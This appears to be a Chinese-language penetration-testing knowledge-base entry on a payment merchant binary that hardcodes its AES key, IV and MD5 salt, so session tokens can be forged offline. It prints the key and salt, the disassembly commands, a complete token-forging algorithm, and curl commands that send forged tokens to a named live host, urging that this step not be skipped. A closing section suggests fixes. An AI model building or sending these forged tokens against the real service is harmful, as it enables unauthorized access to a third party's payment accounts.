# xarr-pay 会话 token：key=IV=`xarr-baozi-token` + MD5 静态盐自校验 ⇒ token 可离线构造

目标：`xrpay.xymzf.cn` 同版本二进制 `xarr-pay-merchant.unpacked`（44MB，ELF64-x86-64，未加壳，not stripped，DWARF 完整）
来源：task#218 / finding_id=4143（离线反汇编，**在线 0 发**）
同类打法参考：二进制里头找会话密钥（本族另有 GoFrame 系 token 池后台，见 kb#27465）

## 0. ⚠️ 先读这条诚实边界

本条目是**静态确证的硬编码密钥缺陷**，不是「已实现登录绕过」：
- ✅ 指令级直读（observed）：硬编码 key/IV、claim 四字段与内存偏移、TTL=0x93a80、validate 判序、key==IV、盐与格式串原文
- ⚠️ 未闭环的部分：**在线验证 0 发**，本轮预算全在反汇编，未实际投递伪造 token
- 因此「能否用伪 token 通过服务端」**尚未证实**；且下方第 6 节指出还有一个 per-user 前置条件
- 证伪条件：取到盐与 fmt 原文、本地复算后与服务端真实 token 解密结果/Hash 对不上；或在线伪 token 回 `401 未登录`（而非业务层错误）

## 1. 前置

- 取得**同版本**服务端二进制（本例已落盘；DWARF 完整才能定位 string header）
- 本机具备 binutils（objdumpy / nm / readelf；例中使用 objdump 等价工具）+ gdb + python3/pycryptodome
- **不需要任何目标凭据**：密钥是编译期常量

## 2. 复现命令 1 — 密钥常量（两条 movabs，Encrypt/Decrypt 两处方法体一致）

```bash
objdump -d --no-show-raw-insn --start-address=0xe46ee0 --stop-address=0xe47180 \
  xarr-pay-merchant.unpacked > d_jwt_encrypt.asm
```
输出关键两条：
```
  e470dc:  movabs $0x6f61622d72726178,%rcx
  e470e9:  movabs $0x696275696e2d697a,%rcx
```
小端拼装 16 字节 → ASCII **`xarr-baozi-token`**
（Decrypt@`0xe47209` / `0xe47216` 出现同一对 movabs；两者紧邻 `call dde7e0 <...crypt_util.AesCBCEncryptStrToHex>` /
`AesCBCDecryptStrToHex`，调用约定显示 key 与 IV 传入**同一块 16 字节常量** ⇒ **key == IV**）
⇒ CWE-798（硬编码凭据）+ CWE-321（硬编码密钥）+ CWE-327（弱/误用密码学）

## 3. 复现命令 2 — Encrypt 判序与 TTL

```bash
objdump -d --no-show-raw-insn --start-address=0xe46ee0 --stop-address=0xe47180 \
  xarr-pay-merchant.unpacked | grep -E 'UnixSec|0x93a80|Md5Encrypt|Sprintf'
```
```
  e46f12:  call b81be0 <...timezone.UnixSec>
  e46f3b:  add  $0x93a80,%rax          # exp = now + 604800s（7 天）
  e46ff6:  call 50abc0 <fmt.Sprintf>   # fmt @0x123eced len=8，4 个参数
  e4700b:  call b0e5e0 <...utility.Md5Encrypt>   # Hash = MD5(fmt(token,uid,exp,salt))
```
随后 `newobject(model.Jwt)` 按偏移写入：`0x0=Id` / `0x10=Token` / `0x18=ExpireTime(int32)` / `0x20=Hash`，
JSON 序列化后 AES 加密。

## 4. 复现命令 3 — validate 是纯自校验（无服务端私钥）

```bash
objdump -d --no-show-raw-insn --start-address=0xe47380 --stop-address=0xe47520 \
  xarr-pay-merchant.unpacked > d_jwt_validate.asm
```
逻辑：`timezone.UnixSec() > ExpireTime` 判过期 → 用**同一 fmt + 同一静态盐**重算 Md5，与结构体内 `Hash` 做字节比对 → 通过即放行。
⇒ 校验只依赖「数据 + 静态盐」，**不存在任何服务端私钥或随机 secret**，故可完全离线复算。

## 5. 复现命令 4 — 离线取盐与格式串原文（关键，决定能否闭环）

string header 地址已定位（`0x19ee980`；fmt 在 `0x123eced`，len=8）。取原文：
```bash
gdb -q -batch -ex 'file xarr-pay-merchant.unpacked' -ex 'x/2gx 0x19ee980'
# 输出 struct{ptr,len} 前 16 字节 → 得 (ptr,len)
# 再按 ptr-0x400000 映射读出 (len) 字节原文
```
本条目已闭环部分（observed）：`0x19ee980` → ptr=`0x1240909` len=**9** = **`ajosigjoi`**；`0x123eced` len=8 = **`%s%d%d%s`**。
⇒ 完整算法：
```
plain = json({"Id":<uid>, "Token":<tok>, "ExpireTime":<ts+604800>,
              "Hash": hex(md5(tok + uid + ts + "ajosigjoi"))})
ct    = AES-128-CBC(PKCS5/PKCS7 pad, key=IV=b"xarr-baozi-token")
token = base64.urlsafe_b64encode(ct).rstrip(b"=")
```
（`Md5Encrypt` 内部为 `md5.Sum` + `fmt("%x")`）

## 6. ★ 投递点，以及「伪 token 为什么可能仍不通」

`middleware.AuthUser`（`0xe4a7c0`–`0xe4a920`）从**两处**取 token：
1. 自定义 HTTP 头
2. Cookie
取出后交 `jwt.(*sJwt).Decrypt` → 校验 → 进 handler。

⚠️ 但 `LoginByJWT`（`efd0e0`）还会用 `memequal` 比对 **user 表偏移 0x70/0x78 的 `Token` 字符串**与 `Jwt.Token` 是否相等。
⇒ **单靠盐不足以访问控制验证**：必须同时满足「该 uid 在 user 表中存在，且其 `Token` 字段与你在 claim 里写的 `Token` 相同（或该字段为空）」。
这就是为什么本条不能直接宣称「可伪造任意 uid 的会话」。

## 7. 在线验证步骤（下一步，成本极低，务必先做）

```bash
# 1) 构造 token（key=IV=xarr-baozi-token，PKCS7，base64url 去 padding）
# 2) 一发投递
curl -sk --noproxy '*' -H "Authorization: <token>"        https://xrpay.xymzf.cn/api/user/info
curl -sk --noproxy '*' -H "Cookie: token=<token>"         https://xrpay.xymzf.cn/api/user/info
```
**判读（两档）**：
- `401 未登录` / 解密失败 ⇒ 伪 token 未被接受（第 6 节的前置条件未满足，或盐/字段口径有误）→ 本条只剩「硬编码密钥事实」
- 业务层错误（如「用户不存在」）/ 200 业务体 ⇒ **验签已过**，伪造成立，可进一步取 `Token` 字段或用空 Token 的账号

★ 这条二档判读是从「疑似」升级为「可复现漏洞」的唯一路径，别跳过。

## 8. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 本地密文解不出 / Hash 对不上 | 盐或 fmt 读错（len 差 1 字节就会全错）；注意 fmt 是 8 字节 `%s%d%d%s`，参数序为 token,uid,ts,salt |
| 解密报 padding 错 | 服务端用的可能是 PKCS5/ZeroPadding 变体；两种都试 |
| base64 解不回 | 用的是 urlsafe 且去掉了 `=`；换标准 base64 试 |
| 投递后恒 401 | 头名不对（两处：自定义头 + Cookie），或第 6 节的 per-user Token 前置未满足 |
| 误以为「拿到盐 = 拿到后台」 | 见第 6 节：`LoginByJWT` 还比对了 user 表的 Token 字段 |

## 9. 修复方向

- key/IV 移出二进制改为运行时 secret（KMS/环境变量），并**确保 key ≠ IV**
- 会话完整性改用带服务端密钥的 HMAC/签名（如 JWT HS256/RS256），不要「MD5(数据 + 静态盐)」
- TTL 7 天过长，且 claim 无 issuer/audience/jti，无法吊销